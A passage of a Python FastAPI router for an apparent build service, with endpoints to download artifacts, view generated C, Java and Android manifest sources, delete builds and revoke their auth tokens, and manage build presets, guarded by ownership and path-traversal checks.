    ".json", ".log", ".txt", ".bak", ".md",
    ".py", ".yml", ".yaml", ".toml", ".rc", ".res", ".def",
}


def _is_downloadable(filename: str) -> bool:
    import os as _os
    if not filename or filename.startswith("."):
        return False
    if "/" in filename or "\\" in filename or ".." in filename:
        return False
    return _os.path.splitext(filename)[1].lower() not in BLOCKED_DOWNLOAD_EXTENSIONS


@router.get("/api/download/{build_id}/{filename}")
@router.head("/api/download/{build_id}/{filename}", include_in_schema=False)
async def download(build_id: str, filename: str, request: Request):
    await _check_build_ownership(build_id, request)
    if not _is_downloadable(filename):
        raise HTTPException(404, "File not found")
    _odir = get_output_dir()
    path = _odir / build_id / filename
    if not path.exists() or not path.is_file():
        raise HTTPException(404, "File not found")
    if not path.resolve().is_relative_to(_odir.resolve()):
        raise HTTPException(403, "Access denied")
    if request.method == "HEAD":
        from fastapi.responses import Response as _R
        return _R(headers={"Content-Length": str(path.stat().st_size),
                            "Content-Disposition": f'attachment; filename="{filename}"'})
    uid = get_request_user_id(request)
    ip = request.client.host if request.client else ""
    ua = request.headers.get("user-agent", "")
    await db.record_download(uid or "", build_id, filename, ip, ua)
    await log_action(uid or "anonymous", "build_download",
                     {"build_id": build_id, "filename": filename}, ip=ip)
    return FileResponse(path, filename=filename)


@router.get("/api/builds/{build_id}/source")
async def view_source(build_id: str, request: Request):
    await _check_build_ownership(build_id, request)
    _odir = get_output_dir()
    build_dir = _odir / build_id
    if not build_dir.exists():
        raise HTTPException(404, "Build not found")
    if not build_dir.resolve().is_relative_to(_odir.resolve()):
        raise HTTPException(403, "Access denied")
    sources = {}
    for f in build_dir.glob("*.c"):
        sources[f.name] = f.read_text()
    for f in build_dir.glob("*.h"):
        sources[f.name] = f.read_text()
    for f in build_dir.rglob("*.java"):
        rel = f.relative_to(build_dir)
        sources[str(rel)] = f.read_text()
    for f in [build_dir / "AndroidManifest.xml"]:
        if f.exists():
            sources[f.name] = f.read_text()
    return {"build_id": build_id, "sources": sources}


@router.delete("/api/builds/{build_id}")
async def delete_build_route(build_id: str, request: Request):
    await _check_build_ownership(build_id, request)
    import shutil
    _odir = get_output_dir()
    build_dir = _odir / build_id
    if not build_dir.exists():
        raise HTTPException(404, "Build not found")
    if not build_dir.resolve().is_relative_to(_odir.resolve()):
        raise HTTPException(403, "Access denied")

    cfg_file = build_dir / "build_config.json"
    token = None
    if cfg_file.exists():
        try:
            cfg = _json.loads(cfg_file.read_text())
            token = cfg.get("http_auth_token")
            if token:
                revoke_http_auth_token(token)
        except Exception:
            pass

    shutil.rmtree(build_dir, ignore_errors=True)
    await db.delete_build(build_id)
    uid = get_request_user_id(request)
    await log_action(uid or "anonymous", "build_delete", {"build_id": build_id})
    if uid:
        _u = await db.get_user_by_id(uid)
        _uname = _u["username"] if _u else uid
        from ..webhooks import notify_build_deleted
        asyncio.ensure_future(notify_build_deleted(username=_uname, build_id=build_id))
    return {"ok": True, "revoked": bool(token)}


@router.get("/api/builds/presets")
async def list_presets(request: Request):
    uid = get_request_user_id(request)
    if not uid:
        raise HTTPException(401, "Not authenticated")
    presets = await db.get_build_presets(uid)
    return presets


@router.post("/api/builds/presets")
async def save_preset(request: Request):
    uid = get_request_user_id(request)
    if not uid:
        raise HTTPException(401, "Not authenticated")
    body = await request_json(request)
    name = (body.get("name") or "").strip()
    config_json = body.get("config_json")
    if not name:
        return JSONResponse({"error": "name required"}, 400)
    if not config_json:
        return JSONResponse({"error": "config_json required"}, 400)
    if isinstance(config_json, dict):
        config_json = _json.dumps(config_json)
    preset_id = secrets.token_hex(8)
    await db.save_build_preset(preset_id, uid, name, config_json)
    return {"ok": True, "id": preset_id, "name": name}


@router.delete("/api/builds/presets/{preset_id}")
async def delete_preset(preset_id: str, request: Request):
    uid = get_request_user_id(request)
    if not uid:
        raise HTTPException(401, "Not authenticated")
    deleted = await db.delete_build_preset(preset_id, uid)
    if not deleted:
        raise HTTPException(404, "Preset not found")
    return {"ok": True}
